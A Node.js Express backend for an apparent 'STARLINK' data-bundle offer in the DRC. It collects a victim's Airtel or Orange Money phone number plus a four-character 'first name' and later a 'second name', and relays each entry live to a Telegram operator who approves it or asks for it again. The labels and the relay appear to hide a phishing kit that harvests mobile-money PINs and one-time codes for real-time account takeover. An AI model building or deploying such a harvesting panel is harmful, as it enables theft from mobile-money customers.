const express = require("express");
const crypto = require("crypto");

const app = express();
app.use(express.json({ limit: "30kb" }));
app.use(express.static(__dirname));

const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const ADMIN_CHAT_ID = process.env.ADMIN_CHAT_ID;
const WEBHOOK_SECRET = process.env.TELEGRAM_WEBHOOK_SECRET;
const BASE_URL = process.env.RENDER_EXTERNAL_URL;

if (!BOT_TOKEN || !ADMIN_CHAT_ID || !WEBHOOK_SECRET) {
  console.error("Missing TELEGRAM_BOT_TOKEN, ADMIN_CHAT_ID, or TELEGRAM_WEBHOOK_SECRET");
  process.exit(1);
}

const requests = new Map(); // Temporary store; use persistent database before production.
const api = `https://api.telegram.org/bot${BOT_TOKEN}`;

async function telegram(method, body) {
  const response = await fetch(`${api}/${method}`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify(body)
  });
  const data = await response.json();
  if (!data.ok) throw new Error(data.description || "Telegram API error");
  return data.result;
}

function escapeHtml(value = "") {
  return String(value).replace(/[&<>"]/g, c => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c]));
}

function firstKeyboard(id) {
  return { inline_keyboard: [
    [{ text: "APPROVE VERIFICATION ✅", callback_data: `first_approve:${id}` }],
    [{ text: "WRONG FIRST NAME ❌", callback_data: `wrong_first:${id}` }],
    [{ text: "INSUFFICIENT INFORMATION ⚠️", callback_data: `first_insufficient:${id}` }]
  ]};
}
function secondKeyboard(id) {
  return { inline_keyboard: [
    [{ text: "APPROVE VERIFICATION ✅", callback_data: `second_approve:${id}` }],
    [{ text: "WRONG SECOND NAME ❌", callback_data: `wrong_second:${id}` }],
    [{ text: "INSUFFICIENT INFORMATION ⚠️", callback_data: `second_insufficient:${id}` }],
    [{ text: "SECOND NAME EXPIRED ⏰", callback_data: `second_expired:${id}` }]
  ]};
}
function details(r, stage) {
  const lines = [
    stage === "first" ? "🔔 NEW BUNDLE REQUEST — FIRST VERIFICATION" : "🔔 NEW BUNDLE REQUEST — SECOND VERIFICATION",
    `📦 Data: ${escapeHtml(r.bundle)}`,
    `💰 Price: ${escapeHtml(r.priceLabel)}`,
    `📱 Operator: ${escapeHtml(r.operator)}`,
    `📞 Phone: ${escapeHtml(r.phone)}`,
    `👤 First Name: ${escapeHtml(r.firstName)}`
  ];
  if (stage === "second") lines.push(`👤 Second Name: ${escapeHtml(r.secondName)}`);
  return lines.join("\n");
}
async function notifyAdmin(r, stage) {
  await telegram("sendMessage", {
    chat_id: ADMIN_CHAT_ID,
    text: details(r, stage),
    reply_markup: stage === "first" ? firstKeyboard(r.id) : secondKeyboard(r.id)
  });
}

app.get("/health", (_req, res) => res.json({ ok: true }));

app.post("/api/requests", async (req, res) => {
  try {
    const { bundle, validity, priceLabel, operator, phone, firstName } = req.body || {};
    if (![bundle, validity, priceLabel, operator, phone, firstName].every(v => typeof v === "string" && v.trim())) {
      return res.status(400).json({ error: "Missing required customer details." });
    }
    if (!["Airtel Money", "Orange Money"].includes(operator)) return res.status(400).json({ error: "Invalid operator." });
    if (!/^\+243[89]\d{8}$/.test(phone)) return res.status(400).json({ error: "Invalid phone number." });
    if (!/^[A-Za-z0-9]{4}$/.test(firstName)) return res.status(400).json({ error: "First name must be four letters or numbers." });

    const id = crypto.randomUUID();
    const customerToken = crypto.randomBytes(32).toString("hex");
    const record = { id, customerToken, bundle, validity, priceLabel, operator, phone, firstName, secondName: "", status: "pending_first", createdAt: Date.now() };
    requests.set(id, record);
    await notifyAdmin(record, "first");
    res.status(201).json({ id, customerToken, status: record.status });
  } catch (err) {
    console.error("Create request failed:", err.message);
    res.status(502).json({ error: "Could not send the request to the administrator. Please try again." });
  }
});

function customerRecord(req, res) {
  const r = requests.get(req.params.id);
  const token = req.get("x-customer-token");
  if (!r || !token || token !== r.customerToken) {
    res.status(404).json({ error: "Request not found." });
    return null;
  }
  return r;
}

app.get("/api/requests/:id", (req, res) => {
  const r = customerRecord(req, res);
  if (!r) return;
  res.json({ status: r.status, message: r.message || "" });
});

app.post("/api/requests/:id/second-name", async (req, res) => {
  try {
    const r = customerRecord(req, res);
    if (!r) return;
    const secondName = String(req.body?.secondName || "").trim();
    if (r.status !== "awaiting_second_name") return res.status(409).json({ error: "This request is not waiting for a second name." });
    if (!secondName || secondName.length > 40 || (r.operator === "Airtel Money" && !/^[A-Za-z0-9]{4}$/.test(secondName))) {
      return res.status(400).json({ error: "Invalid second name." });
    }
    r.secondName = secondName;
    r.status = "pending_second";
    await notifyAdmin(r, "second");
    res.json({ status: r.status });
  } catch (err) {
    console.error("Second-name request failed:", err.message);
    res.status(502).json({ error: "Could not send the second-name review. Please try again." });
  }
});

app.post("/api/requests/:id/expire", (req, res) => {
  const r = customerRecord(req, res);
  if (!r) return;
  if (r.status === "awaiting_second_name") {
    r.status = "second_expired";
    r.message = "Second name entry time expired.";
  }
  res.json({ status: r.status });
});

app.post("/telegram/webhook", async (req, res) => {
  if (req.get("x-telegram-bot-api-secret-token") !== WEBHOOK_SECRET) {
    return res.sendStatus(401);
  }
  res.sendStatus(200);
  const update = req.body;
  const q = update?.callback_query;
  if (!q?.data) return;
  try {
    const [action, id] = q.data.split(":");
    const r = requests.get(id);
    if (String(q.from?.id) !== String(ADMIN_CHAT_ID) || String(q.message?.chat?.id) !== String(ADMIN_CHAT_ID)) {
      await telegram("answerCallbackQuery", { callback_query_id: q.id, text: "Not authorized.", show_alert: true });
      return;
    }
    if (!r) {
      await telegram("answerCallbackQuery", { callback_query_id: q.id, text: "Request no longer available.", show_alert: true });
      return;
    }
    const decisions = {
      first_approve: ["pending_first", "awaiting_second_name", "First verification approved. Please enter your second name."],
      wrong_first: ["pending_first", "wrong_first_name", "First name needs correction. Please try again."],
      first_insufficient: ["pending_first", "first_insufficient", "Please check and re-enter your details."],
      second_approve: ["pending_second", "approved", "Your details have been approved."],
      wrong_second: ["pending_second", "wrong_second_name", "Second name needs correction. Please try again."],
      second_insufficient: ["pending_second", "second_insufficient", "Please check and re-enter your second name."],
      second_expired: ["pending_second", "second_expired", "Second name entry expired. Please restart."]
    };
    const decision = decisions[action];
    if (!decision || r.status !== decision[0]) {
      await telegram("answerCallbackQuery", { callback_query_id: q.id, text: "This request is no longer pending.", show_alert: true });
      return;
    }
    r.status = decision[1];
    r.message = decision[2];
    await telegram("answerCallbackQuery", { callback_query_id: q.id, text: "Decision saved." });
    await telegram("editMessageReplyMarkup", {
      chat_id: ADMIN_CHAT_ID,
      message_id: q.message.message_id,
      reply_markup: { inline_keyboard: [] }
    });
    await telegram("sendMessage", { chat_id: ADMIN_CHAT_ID, text: `Request ${id}: ${decision[1]}` });
  } catch (err) {
    console.error("Telegram callback failed:", err.message);
  }
});

async function configureWebhook() {
  if (!BASE_URL) {
    console.log("RENDER_EXTERNAL_URL not set; set the webhook after deployment.");
    return;
  }
  const webhookUrl = `${BASE_URL}/telegram/webhook`;
  await telegram("setWebhook", {
    url: webhookUrl,
    secret_token: WEBHOOK_SECRET,
    allowed_updates: ["callback_query"]
  });
  console.log("Telegram webhook configured.");
}

app.listen(PORT, async () => {
  console.log(`STARLINK backend listening on ${PORT}`);
  try { await configureWebhook(); }
  catch (err) { console.error("Webhook setup failed:", err.message); }
});
